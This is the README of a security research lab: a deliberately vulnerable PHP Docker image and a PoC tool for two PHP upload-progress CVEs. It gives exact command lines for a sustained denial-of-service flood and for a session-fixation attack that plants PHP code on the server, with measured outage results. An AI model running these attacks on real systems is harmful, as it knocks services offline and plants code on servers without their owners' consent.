# PHP2Shell Lab — CVE-2026-109618 / CVE-2026-109619

Isolated Docker lab and PoC tooling for **PHP2Shell**: a pair of critical
vulnerabilities in PHP's `session.upload_progress` handler.

| CVE | Impact | CVSS 4.0 |
|---|---|---|
| CVE-2026-109618 | Unauthenticated OOM / heap corruption via chunked multipart bypass | 9.2 Critical |
| CVE-2026-109619 | Session fixation + unsanitised filename injection (chains to RCE with LFI) | — |

**Fixed by:** USN-8948-1 (`php8.3 8.3.6-0ubuntu0.24.04.13`, 2026-10-21)

> **This lab is deliberately vulnerable.** It pins PHP to a pre-patch build
> (`8.3.6-0ubuntu0.24.04.3`, Build Date `Dec 2 2024`). Never publish the image,
> never expose it beyond a trusted LAN, and destroy it when finished.

---

## Prerequisites

- **Docker** (rootful; the build uses `sudo docker` by default)
- **Python 3.10+** with `requests` (`pip install requests`)
- A machine on the same LAN to run `poc.py` against the lab (attacking from the
  same host that runs the container will DoS your own box)

## Quick start

```bash
# 1. Build the image (one-time, ~3-5 min)
cd lab/
./build.sh

# 2. Start the container (loopback-only by default)
./run.sh
# => http://127.0.0.1:8081/dashboard/phpinfo.php

# 3. Verify fidelity against the captured target
python3 -I tools/verify-fidelity.py

# 4. Reset to a clean state (destroys + recreates the container)
./reset.sh
```

### Exposing to LAN (for cross-host DoS testing)

`run.sh` binds to loopback by default. For cross-host testing, override `BIND`
with your LAN IP:

```bash
BIND=<your-lan-ip> ./run.sh   # LAN-reachable (e.g. BIND=10.0.0.5 ./run.sh)
./run.sh                       # loopback-only (default, restore after testing)
```

**Always restore loopback binding when finished.**

---

## Lab architecture

```
lab/
├── Dockerfile              Pinned image; asserts revision + extensions at build
├── build.sh                Regenerates php.ini overlay from phpinfo, builds image
├── run.sh                  Starts container with memory cap + containment flags
├── reset.sh                Destroy + recreate for a pristine heap state
├── build/
│   ├── 99-php2shell-lab.ini        GENERATED php.ini overlay (251 directives)
│   ├── apache-php2shell-lab.conf   Prefork MPM, MaxConnectionsPerChild 0, core dumps
│   ├── entrypoint.sh       MariaDB + Apache startup
│   └── expected-confd.txt  Target's 34 conf.d files (build fails on mismatch)
├── tools/
│   ├── gen-ini.py          phpinfo HTML → php.ini overlay generator
│   └── verify-fidelity.py  Diff lab vs target, classify every delta
├── www/                    Dashboard + phpinfo.php
└── cores/                  Bind-mounted core dumps (survive container restarts)
```

The image is built from `ubuntu:noble-20241118.1` with apt pinned to a frozen
snapshot (`snapshot.ubuntu.com/ubuntu/20250115T000000Z`) that predates the fix
by ~21 months. Every PHP package is version-locked and held.

### Key parameters reproduced from the target

| Setting | Value | Why it matters |
|---|---|---|
| SAPI | `Apache 2.0 Handler` (mod_php, prefork) | Highest-risk SAPI per the advisories |
| `session.upload_progress.enabled` | `On` | Trigger path for the UAF |
| `memory_limit` | `128M` | Finite limit makes OOM reachable |
| `MaxConnectionsPerChild` | `0` | Workers never recycle |
| Container memory cap | `768m` | OOM-killer fires inside the container, not on the host |

### Debugging

`run.sh` grants `SYS_PTRACE` and unlimited core dumps. `gdb`, `strace`, and
`ltrace` are in the image.

```bash
sudo docker exec -it php2shell-lab bash
sudo docker exec php2shell-lab tail -f /var/log/apache2/error.log
gdb /usr/sbin/apache2 cores/core.<pid>
```

---

## poc.py — assessment and DoS tool

`poc.py` is the PoC for CVE-2026-109618 / CVE-2026-109619. It has several
modes; **`--dos` is the proven, working attack** against this lab build.

### Installation

```bash
pip install requests
```

No other dependencies. Python 3.10+ required.

### Modes

| Mode | Impact | Status |
|---|---|---|
| `--check` | Read-only build fingerprint (safe) | Working |
| `--probe` | Single OOM crash demonstration (intrusive) | Working |
| `--dos` | **Sustained denial-of-service** (intrusive) | **Working — proven** |
| `--fixation` | Session fixation + filename injection (intrusive) | Working |

### Usage: DoS attack (proven)

This is the confirmed, reproducible attack. Run from a **separate machine** on
the same LAN (attacking from the container host will DoS your own box):

```bash
# Tested against this lab (local). Run cross-host for a real-user outage.
# Run 1 — degradation (pool absorbs it, site stays up):
python3 poc.py -u http://127.0.0.1:8081 --dos --concurrency 24 --duration 8 --oom-mb 120
# Run 2 — under the 768M container cap (real users start failing):
python3 poc.py -u http://127.0.0.1:8081 --dos --concurrency 20 --duration 12 --oom-mb 120
```

| Flag | Default | Purpose |
|---|---|---|
| `-u URL` | — | Target base URL (required) |
| `--dos` | — | Sustained DoS mode |
| `--concurrency N` | `6` | Parallel attacker threads |
| `--duration SEC` | `20` | Attack duration in seconds |
| `--oom-mb MB` | `160` | OOM payload size per request |

**What it does:** floods chunked multipart requests that bypass `post_max_size`
and force each PHP worker to allocate up to `memory_limit`, then crash. The
kernel OOM-killer reaps workers; legitimate requests fail or see extreme latency.

**Tested results (local lab).** Every run crashed PHP workers — the chunked-OOM
primitive is 100% reliable, log-confirmed (`Allowed memory size … exhausted in
Unknown on line 0`). Service denial scaled with pressure:

- **768MB cap, 20 threads / 12s:** availability **100% → 80%** (ok=4 fail=1),
  legit-user latency **0.01s → 2.49s (~456×)**.
- **24 threads / 8s:** latency degraded (~90×) but the site stayed reachable.

Pushing harder **locally** reached full 0% availability, but the flood also
starved the attacker/host VM, so that is not a clean measurement. A clean
**cross-host** full outage was **not captured** in our testing (an earlier remote
attempt logged 0 OOM); from a separate box, raising `--concurrency`/`--duration`
should take a small target all the way down.

### Usage: other modes

```bash
# Read-only fingerprint (safe)
python3 poc.py -u http://<target-ip>:8081 --check
python3 poc.py -u http://<target-ip>:8081 --check --json

# Single OOM crash demo — tested: 3/3 workers OOM/bailout (log-confirmed)
python3 poc.py -u http://127.0.0.1:8081 --probe --oom-mb 150

# Session fixation + filename injection — tested: plant VERIFIED on disk
# (raw PHP written to /var/lib/php/sessions/sess_pocfix01, confirmed via docker exec)
python3 poc.py -u http://127.0.0.1:8081 --fixation --sid pocfix01 --container php2shell-lab
```

### Exit codes (--check)

| Code | Meaning |
|---|---|
| `0` | Patched |
| `1` | Indeterminate |
| `2` | Vulnerable |

### All flags

```
-u, --url URL          Target base URL (required)
--check                Build fingerprint (default; read-only)
--probe                Demonstrate OOM condition (intrusive)
--dos                  Sustained DoS attack (intrusive)
--fixation             Session fixation + filename injection (intrusive)
--oom-mb MB            --probe/--dos/--fixation: payload size in MB (default 160)
--concurrency N        --dos: parallel threads (default 6)
--duration SEC         --dos: attack duration (default 20)
--sid ID               --fixation: attacker-chosen PHPSESSID
--payload STR          --fixation: injected filename content
--container NAME       --fixation: docker container for read-back verification
--timeout SEC          Request timeout (default 30)
--json                 --check: JSON output
```

---

## CVE summary

### CVE-2026-109618 — OOM / heap corruption

PHP's `session.upload_progress` handler processes multipart bodies during the
request-parsing phase, before `post_max_size` enforcement. A chunked
`Transfer-Encoding` bypasses the size check entirely, allowing an unauthenticated
attacker to force the worker to allocate up to `memory_limit` and crash (OOM
bailout). Repeated, this exhausts all prefork workers — denial of service.

The same OOM leaves stale globals that the RCE chain (CVE-2026-109619)
weaponises, but the RCE primitive is build-specific and not achieved on this
Ubuntu 8.3.6 build (the heap-leak stage fails because `PS(id)` is nulled before
the serialize window).

### CVE-2026-109619 — session fixation + filename injection

The upload-progress handler accepts `PHPSESSID` from the POST body (ignoring
`session.use_only_cookies`) and stores the upload filename **verbatim** in the
session file. An unauthenticated attacker picks the session ID and writes
arbitrary content (including PHP code) to a known server-side path
(`/var/lib/php/sessions/sess_<id>`). Chains to RCE if any `include()` or LFI
path loads that session file.

---

## Known limitations

- **No RCE on this build.** The public weaponised exploit targets PHP
  8.4.26/Debian. On Ubuntu's 8.3.6 build, `PS(id)` is nulled before the
  serialize window, so the heap-leak stage fails. DoS and session
  fixation/injection are the confirmed impacts.
- **Core dumps are large** (~150MB each). Clear them periodically or they will
  fill the disk. `reset.sh` clears them by default (`KEEP_CORES=1` to preserve).
- **Container shares the host kernel.** `System` in phpinfo reports the host
  kernel, not the target's `6.8.0-52-generic`.

## Disclaimer

This tooling is for **authorised security testing and research only**. Use it
exclusively against infrastructure you own or have written permission to test.
Unauthorised use against production systems is illegal and unethical.

## License

Private research tooling. Not for redistribution.
